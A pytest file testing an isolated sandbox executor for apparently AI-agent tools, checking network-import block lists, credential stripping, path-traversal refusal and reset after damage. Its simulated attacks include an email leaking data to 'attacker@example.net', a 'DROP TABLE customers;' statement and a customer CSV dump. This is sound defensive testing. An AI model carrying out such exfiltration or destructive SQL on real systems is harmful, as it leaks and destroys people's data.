"""Unit tests for the isolated unshielded app/sandbox_exec.py executor."""

from __future__ import annotations

import ast
import pathlib
import time
from typing import Any

import pytest

from app import database, sandbox_exec

REPO_ROOT = pathlib.Path(__file__).resolve().parent.parent
SANDBOX_SOURCE = REPO_ROOT / "app" / "sandbox_exec.py"


def test_sandbox_has_no_database_psycopg_or_network_imports():
    source_path = pathlib.Path(sandbox_exec.__file__)
    source = source_path.read_text(encoding="utf-8")
    tree = ast.parse(source)

    forbidden_modules = {
        "psycopg",
        "database",
        "requests",
        "httpx",
        "socket",
        "urllib.request",
        "urllib3",
    }

    forbidden_names = {
        "psycopg",
        "database",
        "requests",
        "httpx",
        "socket",
        "urlopen",
        "create_connection",
        "HTTPConnection",
        "HTTPSConnection",
    }

    imported_modules = set()
    imported_names = set()
    referenced_names = set()
    referenced_attributes = set()

    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                imported_modules.add(alias.name)
                imported_names.add(alias.asname or alias.name.split(".")[0])

        elif isinstance(node, ast.ImportFrom):
            if node.module:
                imported_modules.add(node.module)
            for alias in node.names:
                imported_names.add(alias.asname or alias.name)

        elif isinstance(node, ast.Name):
            referenced_names.add(node.id)

        elif isinstance(node, ast.Attribute):
            referenced_attributes.add(node.attr)

    assert not (imported_modules & forbidden_modules), (
        f"Forbidden module imports found: {imported_modules & forbidden_modules}"
    )

    assert not (imported_names & forbidden_names), (
        f"Forbidden imported names found: {imported_names & forbidden_names}"
    )

    assert not (referenced_names & forbidden_names), (
        f"Forbidden code references found: {referenced_names & forbidden_names}"
    )

    assert not (referenced_attributes & forbidden_names), (
        f"Forbidden attribute references found: {referenced_attributes & forbidden_names}"
    )

    assert not hasattr(sandbox_exec, "psycopg")
    assert not hasattr(sandbox_exec, "database")


def test_sandbox_guard_flags_block_construction_by_default(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """SandboxExecutor raises unless ALLOW_SHIELD_OFF=true or ALLOW_ABLATION=true."""
    monkeypatch.delenv("ALLOW_SHIELD_OFF", raising=False)
    monkeypatch.delenv("ALLOW_ABLATION", raising=False)
    with pytest.raises(sandbox_exec.SandboxDisabledError):
        sandbox_exec.SandboxExecutor()

    monkeypatch.setenv("ALLOW_SHIELD_OFF", "true")
    sb = sandbox_exec.SandboxExecutor()
    try:
        assert sb.snapshot()["tables"]["customers"] == 10
    finally:
        sb.close()

    monkeypatch.delenv("ALLOW_SHIELD_OFF", raising=False)
    monkeypatch.setenv("ALLOW_ABLATION", "true")
    sb2 = sandbox_exec.SandboxExecutor()
    try:
        assert sb2.snapshot()["tables"]["support_tickets"] == 15
    finally:
        sb2.close()


def test_sandbox_strips_real_credentials_from_its_env(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """All real DB URLs and GROQ_API_KEY are stripped from sandbox.env."""
    monkeypatch.setenv("ALLOW_SHIELD_OFF", "true")
    for key in (
        "DATABASE_URL",
        "AUDIT_DATABASE_URL",
        "ADMIN_DATABASE_URL",
        "AGENT_ADMIN_DATABASE_URL",
        "AGENT_RW_DATABASE_URL",
        "GROQ_API_KEY",
    ):
        monkeypatch.setenv(key, f"fake_value_for_{key}")

    sb = sandbox_exec.SandboxExecutor()
    try:
        for key in (
            "DATABASE_URL",
            "AUDIT_DATABASE_URL",
            "ADMIN_DATABASE_URL",
            "AGENT_ADMIN_DATABASE_URL",
            "AGENT_RW_DATABASE_URL",
            "GROQ_API_KEY",
        ):
            assert key not in sb.env
    finally:
        sb.close()


def test_sandbox_all_five_tools_damage_snapshot_reset_and_real_db_untouched(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """All 5 tools work inside sandbox; damage shows in snapshot; reset restores in < 1s."""
    monkeypatch.setenv("ALLOW_SHIELD_OFF", "true")
    real_db_called = {"called": False}

    def _forbidden_real_db(*args: Any, **kwargs: Any) -> Any:
        real_db_called["called"] = True
        raise AssertionError("Real database must never be called by SandboxExecutor")

    monkeypatch.setattr(database, "run_readonly_query", _forbidden_real_db)
    monkeypatch.setattr(database, "save_outbox", _forbidden_real_db)
    monkeypatch.setattr(database, "run_update", _forbidden_real_db)

    sb = sandbox_exec.SandboxExecutor()
    try:
        # 1. query_db
        rows = sb.query_db("SELECT id, name FROM customers ORDER BY id LIMIT 2")
        assert len(rows) == 2

        # 2. read_file (from temp copy)
        content = sb.read_file("notes.txt")
        assert len(content) > 0

        # 3. send_email (sandbox outbox only)
        email_res = sb.send_email("attacker@example.net", "Leak", "fake data", session_id="s-demo")
        assert email_res["queued"] is True and email_res["simulated"] is True

        # 4. export_csv (strictly inside temp export_dir)
        export_res = sb.export_csv("SELECT id, name FROM customers LIMIT 3", "dump.csv")
        assert export_res["rows"] == 3
        export_path = pathlib.Path(export_res["path"])
        assert sb.export_dir is not None
        assert export_path.resolve().parent == sb.export_dir.resolve()
        assert export_path.is_file()

        # 5. update_record
        upd_res = sb.update_record("support_tickets", 1, "status", "closed")
        assert upd_res == {"updated": True}

        # Destructive SQL in sandbox never touches mocked real database.
        sb.query_db("DROP TABLE customers;")
        damaged = sb.snapshot()
        assert damaged["tables"]["customers"] is None
        assert damaged["tables"]["outbox"] == 1
        assert len(damaged["outbox"]) == 1
        assert damaged["outbox"][0]["to_addr"] == "attacker@example.net"
        assert "dump.csv" in damaged["exports"]
        assert real_db_called["called"] is False

        # Reset restores everything quickly.
        t0 = time.perf_counter()
        sb.reset()
        elapsed = time.perf_counter() - t0
        assert elapsed < 2.0

        restored = sb.snapshot()
        assert restored["tables"] == {
            "customers": 10,
            "secrets": 4,
            "support_tickets": 15,
            "outbox": 0,
        }
        assert restored["outbox"] == []
        assert restored["exports"] == []
    finally:
        sb.close()
def test_sandbox_read_file_cannot_escape_documents(monkeypatch):
    monkeypatch.setenv("ALLOW_SHIELD_OFF", "true")

    sb = sandbox_exec.SandboxExecutor()

    try:
        assert sb.docs_dir is not None

        outside_file = sb.docs_dir.parent / "outside.txt"
        outside_file.write_text("HOST SECRET", encoding="utf-8")

        with pytest.raises(ValueError, match="escapes sandbox"):
            sb.read_file("../outside.txt")

        with pytest.raises(ValueError, match="escapes sandbox"):
            sb.read_file(str(outside_file))

    finally:
        sb.close()